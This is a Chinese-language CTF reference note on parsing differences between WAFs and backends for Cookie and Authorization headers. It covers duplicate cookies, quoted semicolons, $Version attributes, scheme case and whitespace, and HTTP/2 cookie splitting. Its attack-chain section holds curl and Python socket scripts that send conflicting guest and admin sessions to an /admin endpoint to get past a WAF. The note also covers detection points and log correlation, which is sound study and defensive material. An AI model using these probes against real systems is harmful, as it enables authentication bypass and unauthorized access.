---
title: CTF Web - Cookie/Authorization 解析差异
categories: ["web"]
topics: ["Cookie 解析", "Authorization", "重复请求头", "WAF 与后端差异", "鉴权绕过"]
signals: ["同一请求出现两条及以上 Cookie 头", "WAF 日志只记录一个 Cookie 值而应用取到另一个", "Cookie 中出现 $Version 或 $Path 等遗留属性", "Cookie 值内含引号包裹的分号", "Authorization 方案名大小写异常或前导空白", "同一 session 在不同接口鉴权结果漂移", "Set-Cookie 的 Path/Domain 与请求 Cookie 不匹配", "访问日志 $http_cookie 与应用日志中的 session 值不一致"]
load_when: "遇到重复 Cookie、Authorization 变体、WAF 与后端取值不一致或鉴权结果漂移时读取"
---

# CTF Web - Cookie/Authorization 解析差异
> **适用版本**：HTTP/1.1 与 HTTP/2；RFC 6265/6265bis、RFC 7617、RFC 9110；nginx 1.20+、Apache 2.4.x、Tomcat 9/10、PHP 8.x、Node 18+ 等常见栈，具体行为以版本窗口为准。
> **最后更新**：2026-12-14
> **覆盖**：重复 Cookie 头、引号与遗留属性、Authorization 方案名/空白/重复头、HTTP/2 cookie 拆分，以及 WAF 与后端的取值分歧。
> **参考**：RFC 6265 §4.2、RFC 6265bis 草案、RFC 7617 §2、RFC 9110 §11、RFC 7540 §8.1.2.5（详见文末）。
> **边界**：与 `knowledge/web-waf-bypass-parser-discrepancy.md` 的分工：该文覆盖头名大小写、重复头、折行等通用解析矩阵，本文只聚焦鉴权值（Cookie/Authorization）在 WAF 与后端之间的取值分歧与越权验证。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

鉴权解析差异的判定核心是「同一条请求，两个组件看到不同身份」。先收集下面这些信号，再决定往哪个方向构造。

- 同一请求在 Burp 里显示两条 `Cookie` 头，WAF 日志只有一条 → WAF 只取首条或做了合并，后端可能取另一条。
- 用低权限 Cookie 访问返回 403，换成同一 session 的另一种写法返回 200 → 解析器对属性/引号的处理不同。
- 应用日志里的 `session_id` 与访问日志 `$http_cookie` 中的值不一致 → 中间件改写或后端取了不同片段。
- Cookie 值里出现 `"`、`;`、`$Version=`、`$Path=` 等非业务字符 → 典型的解析器歧义探测。
- `Authorization: basic`（小写）、`Authorization:  Basic`（双空格）、`Authorization:\tBasic` 中任一能通过而标准写法被拦 → WAF 规则大小写/空白处理有缺口。
- 同一账号在两个接口的鉴权结果不同，且两个接口由不同语言/框架实现 → 解析矩阵不一致。
- `Set-Cookie` 返回的 `Path=/admin` 与请求实际携带的 Cookie 路径不符 → 可能是 Cookie tossing 或路径遮蔽。
- HTTP/2 连接抓包看到多个 `cookie` 字段，而 HTTP/1.1 下只有一条 → 客户端或中间件按 RFC 7540 拆分 Cookie。
- WAF 拦截页显示的规则 ID 与请求实际参数无关，但换一种 Cookie 写法就放行 → 规则匹配的是规范化后的值。
- 响应体里出现两个同名 session 的调试输出（如 `PHPSESSID` 打印两次）→ 后端解析出重复键，需确认取首还是取尾。
- 同一 trace 在 WAF 与应用的鉴权主体不同 → 取值分歧的残留证据/检测点，优先按该 trace 复核两侧原始头。

## 核心知识点

### Cookie 的线格式与重复头

RFC 6265 §4.2.1 定义的 `cookie-string` 是 `cookie-pair *( ";" SP cookie-pair )`，规范预期客户端只发一条 `Cookie` 头。但现实中的服务器、代理、WAF 都要容忍非规范输入，容忍方式各不相同。

- HTTP/1.1 头字段允许重复出现，`Cookie` 不是逗号分隔的列表字段，重复时如何合并没有统一规定；有的代理保留两条，有的用 `; ` 拼接，有的只取第一条。
- 后端框架常见策略：PHP 以 `;` 分割后「后者覆盖前者」；Java Servlet `getCookies()` 返回数组，业务代码常取 `[0]`；Node `cookie` 包逐键赋值，通常后者覆盖；Python `SimpleCookie` 同样倾向后者。具体以框架版本文档为准。
- WAF 常见策略：只解析第一条 `Cookie` 头，或把多条按字面拼接后交给正则；正则里的 `[^;]+` 会把引号内的分号也当作分隔符。
- 判定方法：发 `Cookie: sid=low` 与 `Cookie: sid=high` 两条，观察应用实际使用哪个身份；再交换顺序，确认是「首条优先」还是「末条优先」。
- 这类差异在 CTF 中通常用于「WAF 按低权限 session 放行、后端按高权限 session 鉴权」，前提是两处取值确实不同。

### 引号、$Version 与属性遮蔽

RFC 6265 的 `cookie-octet` 明确排除分号，因此 `Cookie: sid="a;b"` 在严格解析器里是非法值；但大量实现把双引号当成「整体字符串」处理，形成天然分歧。

- 严格解析器：在第一个 `;` 处截断，得到 `sid="a`，后续 `b"` 被当成新 cookie 名；宽松解析器：识别引号，得到 `sid=a;b`。
- `$Version=1`、`$Path=/`、`$Domain=` 来自已废弃的 RFC 2965/RFC 2109；现代解析器多把它当普通 cookie 名，老解析器当属性。WAF 与后端对 `$Version` 的处理差异可用来制造「WAF 看到属性、后端看到键值」。
- 属性遮蔽：同名 cookie 按 `Path` 长度优先、再按创建时间排序；子域可给父域设置同名 cookie（cookie tossing），导致后端取到攻击者控制的值而 WAF 仍按旧值判定。
- 空格处理：`Cookie: sid = admin` 中，宽松解析器会 trim 成 `sid=admin`，严格解析器得到键名 `sid `（带空格），业务取 `sid` 时取不到。
- 大小写：cookie 名按 RFC 是大小写敏感的，但部分 WAF 规则会统一小写；`SID` 与 `sid` 在两个组件里可能被当成同一个或两个不同的键。
- 百分号编码：cookie-octet 允许 `%`，部分框架读取后再 URL 解码，WAF 可能只解码一次；双重编码（`%2561`）会产生「WAF 看到 `%61`、后端看到 `a`」的分歧。

### Authorization 方案与空白

RFC 7617 规定 `Basic` 方案名大小写不敏感，凭证是 base64；RFC 9110 把 `Authorization` 定义为单值字段，但解析实现仍有大量回旋空间。

- 方案名大小写：`Basic`、`basic`、`BASIC` 在合规后端都应接受；WAF 若用 `^Basic\s+` 匹配，小写即可绕过。
- 空白：字段值允许 OWS，方案与凭证之间要求至少一个空格；`Basic\t<token>`、`Basic  <token>`（双空格）、`Basic <token>` 在多数后端都能解析，WAF 正则可能只认单个空格。
- 前导空白：`Authorization:  Basic xxx` 中冒号后的两个空格，严格实现会 trim，正则实现可能把第一个空格当值的一部分而匹配失败。
- 重复头：`Authorization` 是单值字段，重复时规范未定义合并；部分代理用逗号拼接，后端 `getHeader` 可能返回拼接串或首条，取决于服务器。
- Basic 凭证中的冒号：RFC 7617 规定 user-id 不得含冒号，解析器通常按第一个冒号分割；若实现按最后一个冒号分割，`user:pass:extra` 这类输入会产生不同用户名。
- `Bearer`、`Digest` 等方案同理：方案名大小写、token68 字符集、逗号分隔的 auth-param 都是分歧点；本文以 Basic 为主，其余可类推。

### HTTP/2 下的 Cookie 拆分

RFC 7540 §8.1.2.5 允许客户端把 `Cookie` 头拆成多个 `cookie` 字段发送，接收端再以 `; ` 重新拼接。这给「重复 Cookie」提供了合规外衣。

- HTTP/2 头名必须小写，`Cookie` 与 `cookie` 在 H2 层是同一个字段名；WAF 若按 HTTP/1.1 的原始大小写匹配，可能漏掉。
- 拆分后每个字段都可能是独立 header，中间件可能只取第一个字段；后端按规范拼接后得到完整 cookie 串，二者取值不同。
- 判定：用 `nghttp` 或支持 H2 的客户端发两个 `cookie` 字段，观察 WAF 日志条数与后端解析结果。
- 若前置层把 H2 降级为 H1.1，拆分字段通常会被合并成一条 `Cookie`，此时分歧消失；是否降级要看 `:authority`、`Connection` 等头是否出现。
- 注意：H2 下没有 `Transfer-Encoding`，不要把 chunked 的构造直接搬过来。

### 时效性：当前版本窗口与失效分层

| 技术 | 引入版本 | 生效条件 | 2025–2026 现状 |
| --- | --- | --- | --- |
| 重复 Cookie 头 | HTTP/1.1 起 | 前置层保留多条且与后端取值策略不同 | 条件可用：云 WAF 多已规范化，需按产品实测 |
| 引号内分号 | 解析器实现差异 | WAF 与后端对引号处理不一致 | 条件可用：严格实现普遍拒绝，价值在探测 |
| `$Version`/`$Path` 遗留属性 | RFC 2109/2965 时代 | 老解析器与中间件混用 | 已大幅失效：现代框架多按普通 cookie 名处理 |
| Authorization 方案名大小写 | RFC 7617 | WAF 规则大小写敏感 | 条件可用：主流 WAF 已做大小写归一，仍需逐条验证 |
| Authorization 前导/多重空白 | RFC 9110 OWS | WAF 正则未做空白归一 | 条件可用：常见于自研规则 |
| 重复 Authorization 头 | RFC 9110 单值字段 | 代理合并策略与后端读取策略不同 | 条件可用：取决于具体服务器实现 |
| HTTP/2 Cookie 拆分 | RFC 7540 §8.1.2.5 | 客户端支持 H2 且前置层不强制合并 | 条件可用：H2 普及后仍是稳定探测面 |
| Cookie tossing | RFC 6265 域/路径规则 | 存在可控子域或路径覆盖 | 条件可用：依赖部署拓扑，非纯解析问题 |

### 残留证据/检测点

- WAF 审计日志：`REQUEST_HEADERS:Cookie` 的条数与值、`REQUEST_HEADERS:Authorization` 的原始大小写；多数产品只记一条，需与 pcap 对照才能发现重复头。
- Web 服务器访问日志：nginx `$http_cookie`、Apache `%{Cookie}i`；若只显示一条而 pcap 有两条，说明前置层已合并或丢弃。
- 应用日志：session id、认证主体、`getCookies()` 数组长度、`$_COOKIE` 键列表；这是确认「后端实际取了哪个值」的直接残留证据/检测点。
- 响应头：`Set-Cookie` 的 `Path`/`Domain`/`SameSite` 与请求携带值不一致，往往说明发生了路径遮蔽或 cookie tossing。
- 抓包：`tcpdump -A -s 0 'tcp port 80'` 看原始头顺序；H2 用 `nghttp -v` 看 `cookie` 字段拆分。
- 关联分析：同一 `X-Request-Id` 在 WAF 与应用的鉴权结果不同，是最强的检测点，比单看某一侧日志可靠。

## 攻击链与解题流程

### Step 1 建立重复 Cookie 基线

**目的**：确认目标是否接受多条 `Cookie` 头，以及应用最终使用的是首条还是末条，为后续构造提供方向。

**命令**：

```bash
# 用两个不同身份的 session 同时发送，观察返回角色
curl -sS -H 'Cookie: sid=guest-token' -H 'Cookie: sid=admin-token' \
     -H 'X-Debug: 1' http://target/whoami -D - -o /tmp/whoami.out
cat /tmp/whoami.out
```

**失败分支**：若 curl 只发出了一条（用 `-v` 确认），改用 Python 原始 socket 手写两条头；若返回 400，说明前置层拒绝重复 Cookie，转 Step 2 的引号/属性变体。

### Step 2 识别解析器策略

**目的**：用无害的回显接口确认「同名键取首还是取尾」「引号内分号如何处理」「$Version 是否被当属性」，建立目标栈的解析画像。

**命令**：

```python
# cookie_probe.py：一次连接发送多条 Cookie 头，回显服务端解析结果
import socket

def send(cookie_lines):
    req = b"GET /debug/cookies HTTP/1.1\r\nHost: target\r\n"
    req += b"".join(b"Cookie: " + c + b"\r\n" for c in cookie_lines)
    req += b"Connection: close\r\n\r\n"
    s = socket.create_connection(("target", 80), timeout=10)
    s.sendall(req)
    print(s.recv(65535).decode("latin-1"))

send([b"a=1", b"a=2"])
send([b'sid="x;y"'])
send([b"$Version=1; sid=admin"])
```

**失败分支**：若回显接口不存在，改用登录后的「当前用户」接口，用不同身份 token 交叉比对；若服务端对重复头直接 400，记录为「严格合并」，转向 Authorization 面。

### Step 3 构造 WAF 与后端的取值分歧

**目的**：让 WAF 按低权限值判定、后端按高权限值鉴权，验证越权是否成立；核心是控制两条头的顺序与写法。

**命令**：

```python
# split_cookie.py：按目标解析策略选择顺序，逐次验证
import socket

def probe(order):
    lines = [b"sid=guest-token", b"sid=admin-token"] if order == "guest-first" else [b"sid=admin-token", b"sid=guest-token"]
    req = b"GET /admin HTTP/1.1\r\nHost: target\r\n"
    req += b"".join(b"Cookie: " + c + b"\r\n" for c in lines)
    req += b"Connection: close\r\n\r\n"
    s = socket.create_connection(("target", 80), timeout=10)
    s.sendall(req)
    resp = s.recv(65535).decode("latin-1")
    print(order, resp.split("\r\n")[0])

for order in ("guest-first", "admin-first"):
    probe(order)
```

```bash
# 对照：同一逻辑用单条 Cookie 发送，确认基线拦截行为
curl -sS -o /dev/null -w '%{http_code}\n' -H 'Cookie: sid=guest-token' http://target/admin
curl -sS -o /dev/null -w '%{http_code}\n' -H 'Cookie: sid=admin-token' http://target/admin
```

**失败分支**：若两种顺序都被 WAF 拦截，说明 WAF 解析了全部头或按最严格值判定；改试 `$Version` 属性遮蔽或引号内分号，把「WAF 看到的值」与「后端看到的值」进一步拉开。若两种顺序都 200，说明该接口本身没有鉴权，换有权限判定的接口重测。

### Step 4 验证 Authorization 变体

**目的**：在 Basic/Bearer 场景下确认方案名大小写、空白与重复头能否让 WAF 与后端产生不同判断。

**命令**：

```bash
# 生成 base64 后分别用标准/小写/多空格写法请求
TOKEN=$(printf 'admin:secret' | base64 -w0)
for h in "Basic $TOKEN" "basic $TOKEN" "Basic  $TOKEN" $'Basic\t'"$TOKEN"; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -H "Authorization: $h" http://target/admin)
  printf '%q -> %s\n' "$h" "$code"
done
```

**失败分支**：若全部返回 401，说明后端只接受标准写法或 token 本身无效；先用已知有效 token 验证基线，再逐个改方案名。若标准写法被 WAF 403 而小写 200，记录为规则大小写缺口；若都 200，则 WAF 未覆盖该接口。

### Step 5 对齐日志确认残留

**目的**：确认差异不是偶然，而是可重复的解析分歧；同时留下 WAF 侧与应用侧的对照证据。

**命令**：

```bash
# 同一 trace 下对比 WAF 与应用的 Cookie 记录
TRACE=$(date +%s)
curl -sS -H "X-Request-Id: $TRACE" -H 'Cookie: sid=guest-token' -H 'Cookie: sid=admin-token' \
     http://target/admin -o /tmp/admin.out -w '%{http_code}\n'
grep "$TRACE" /var/log/waf/audit.log | grep -i cookie
grep "$TRACE" /var/log/app/auth.log | grep -i session
```

**失败分支**：若日志无 trace id，用源 IP + 秒级时间窗关联；若 WAF 日志只存规范化后的值，需同时保留 pcap 作为原始证据。若两次请求结果不稳定，说明存在会话竞态或负载均衡多实例，先固定后端再测。

## 常见变体与绕过

1. **重复 Cookie 头（首条/末条）**：两条同名头，WAF 取首、后端取末或相反；条件是前置层不拒绝重复头，差异取决于框架。
2. **逗号拼接 Cookie**：代理把多条 Cookie 用 `, ` 合并，后端按逗号再分割，得到与 WAF 不同的键值；条件是代理启用了合并策略。
3. **引号内分号**：`sid="a;b"`，WAF 按分号截断、后端按引号整体取值；条件是两端对引号处理不一致。
4. **`$Version` 属性遮蔽**：把 `$Version=1` 放在真实 cookie 前，老解析器当属性跳过，新解析器当独立键；差异是版本兼容层。
5. **键名尾随空格**：`sid =admin`，宽松解析器 trim、严格解析器保留空格；WAF 正则可能匹配 `sid` 而业务取不到。
6. **Cookie 名大小写**：`SID=admin` 与 `sid=guest` 并存，大小写敏感的后端视为两个键，WAF 归一后只看一个。
7. **Authorization 方案名小写/混合大小写**：`basic`、`BaSiC` 绕过大小写敏感规则，合规后端仍接受。
8. **Authorization 多重空白或制表符**：`Basic\t token`、`Basic  token` 绕过按单空格写的正则。
9. **重复 Authorization 头**：两条不同凭证，代理合并/后端取首导致身份歧义；条件是服务器未拒绝重复单值字段。
10. **Basic 凭证冒号分割差异**：`user:pass:extra` 在「首个冒号」与「最后一个冒号」实现下得到不同用户名。
11. **HTTP/2 Cookie 拆分**：多个 `cookie` 字段，前置层只取首个，后端按规范拼接；条件是 H2 端到端不降级。
12. **百分号双重编码**：`%2561` 在 WAF 解一次、后端解两次时变成不同值，常用于绕过基于解码值的规则。

## 工具与脚本模板

| 工具/模板 | 用途 | 关键参数或注意点 |
| --- | --- | --- |
| `curl` | 快速构造重复头 | `-H 'Cookie: a=1' -H 'Cookie: a=2'`，用 `-v` 确认实际发送 |
| Burp Suite Repeater | 手工改头顺序与大小写 | 关闭自动规范化，查看 raw 请求 |
| `mitmproxy` | 观察代理合并行为 | 对比客户端原始头与服务端收到头 |
| Python `socket` | 精确控制多条同名头 | 不要用 `requests`，它会合并部分头 |
| `nghttp` | HTTP/2 Cookie 拆分 | `-v` 看 `cookie` 字段与 `:authority` |
| `tcpdump` | 抓原始头 | `-A -s 0 'tcp port 80'` |
| `ngrep` | 按正则匹配 Cookie 行 | `ngrep -q -W byline 'Cookie:' port 80` |
| `openssl s_client` | 手工 H2/ALPN 协商 | `-alpn h2` 后配合 nghttp |
| WAF 审计日志 | 对照 WAF 取值 | 查 `REQUEST_HEADERS` 与规则 ID |
| 应用 debug 接口 | 回显解析结果 | 仅限授权测试环境，避免泄露真实 session |
| `jq` | 整理 JSON 日志 | 按 trace id 聚合 WAF 与应用记录 |

下面是一个只读脚本：输入一条原始 `Cookie` 头字符串，按三种常见策略模拟解析结果，用于对照目标行为，不发送任何请求。

```python
#!/usr/bin/env python3
# cookie_parse_matrix.py —— 只读模拟三种 Cookie 解析策略
# 用法: python3 cookie_parse_matrix.py 'sid="a;b"; $Version=1; sid=admin'
import sys


def split_naive(header: str):
    """按分号硬切，键值都 strip，后者覆盖前者。"""
    out = {}
    for part in header.split(";"):
        if "=" in part:
            k, v = part.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def split_quoted(header: str):
    """识别双引号，引号内的分号不切分。"""
    out, buf, quote = {}, "", False
    for ch in header:
        if ch == '"':
            quote = not quote
            buf += ch
        elif ch == ";" and not quote:
            if "=" in buf:
                k, v = buf.split("=", 1)
                out[k.strip()] = v.strip().strip('"')
            buf = ""
        else:
            buf += ch
    if "=" in buf:
        k, v = buf.split("=", 1)
        out[k.strip()] = v.strip().strip('"')
    return out


def split_first_wins(header: str):
    """按分号硬切，但同名键保留第一次出现的值。"""
    out = {}
    for part in header.split(";"):
        if "=" in part:
            k, v = part.split("=", 1)
            out.setdefault(k.strip(), v.strip())
    return out


if __name__ == "__main__":
    raw = sys.argv[1] if len(sys.argv) > 1 else 'sid="a;b"; $Version=1; sid=admin'
    print("naive(last wins):", split_naive(raw))
    print("quoted-aware    :", split_quoted(raw))
    print("first wins      :", split_first_wins(raw))
```

## 易错点与验证

| 易错点 | 现象 | 正确做法 |
| --- | --- | --- |
| 用 `requests` 发重复 Cookie | 库会把同名头合并，测不到分歧 | 用 `socket` 或 `http.client` 手写原始头 |
| 只看 WAF 拦截页 | 拦截页可能展示规范化后的值 | 同时抓 pcap 与应用日志，确认原始字节 |
| 把 Cookie 名当大小写不敏感 | `SID` 与 `sid` 在后端可能是两个键 | 按 RFC 6265 视为大小写敏感，逐框架验证 |
| 忽略 `Path`/`Domain` 排序 | 同名 Cookie 取值与发送顺序不符 | 查 RFC 6265 §5.4 的排序规则与浏览器实现 |
| 在 H2 上复用 H1 构造 | H2 没有 `Transfer-Encoding`，头名强制小写 | 用 `nghttp` 单独验证 H2 行为 |
| 把 `$Version` 当标准属性 | 现代框架多不识别 RFC 2965 | 先用回显接口确认，再决定是否使用 |
| 忽略代理合并 | 前端看到两条、后端看到一条 | 在每一跳抓包，定位合并点 |
| 把 401 当解析失败 | token 本身可能无效 | 先用已知有效凭证建立基线，再改变写法 |

验证清单：① 原始请求在 pcap 中确实有两条 Cookie；② WAF 日志记录的条数与值；③ 应用回显的解析结果；④ 同一 trace 的鉴权结果可重复。四项齐全再判定为「解析差异导致越权」，否则只能标注为「疑似」。

## 进阶方向

1. **框架解析矩阵**：对 PHP、Java、Node、Python、Go 的主流框架做同名键、引号、空格的差分测试，形成可检索的矩阵。
2. **HTTP/2 头字段语义**：研究 `cookie` 拆分、`authorization` 在 H2 下的多值处理与代理降级行为。
3. **Cookie tossing 与域边界**：结合子域接管、`Domain` 属性与 `SameSite` 策略，评估会话固定与越权链路。
4. **WAF 规范化管线**：拆解 URL 解码、Unicode 归一、大小写折叠的执行顺序，找「解码前后取值不同」的稳定缺口。
5. **日志取证**：建立 WAF、反代、应用三侧 session 关联方法，量化「日志只记一条」造成的取证盲区。

## 参考来源

- [RFC 6265 HTTP State Management Mechanism](https://www.rfc-editor.org/rfc/rfc6265.html)（访问于 2026-12-14）
- [RFC 6265bis Cookies HTTP State Management Mechanism（草案）](https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/)（访问于 2026-12-14）
- [RFC 7617 The 'Basic' HTTP Authentication Scheme](https://www.rfc-editor.org/rfc/rfc7617.html)（访问于 2026-12-14）
- [RFC 7235 HTTP/1.1 Authentication](https://www.rfc-editor.org/rfc/rfc7235.html)（访问于 2026-12-14）
- [RFC 9110 HTTP Semantics](https://www.rfc-editor.org/rfc/rfc9110.html)（访问于 2026-12-14）
- [RFC 7540 HTTP/2，§8.1.2.5 Cookie 头拆分](https://www.rfc-editor.org/rfc/rfc7540.html)（访问于 2026-12-14）
- [MDN Cookie 头](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cookie)（访问于 2026-12-14）
- [MDN Authorization 头](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Authorization)（访问于 2026-12-14）
- [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)（访问于 2026-12-14）
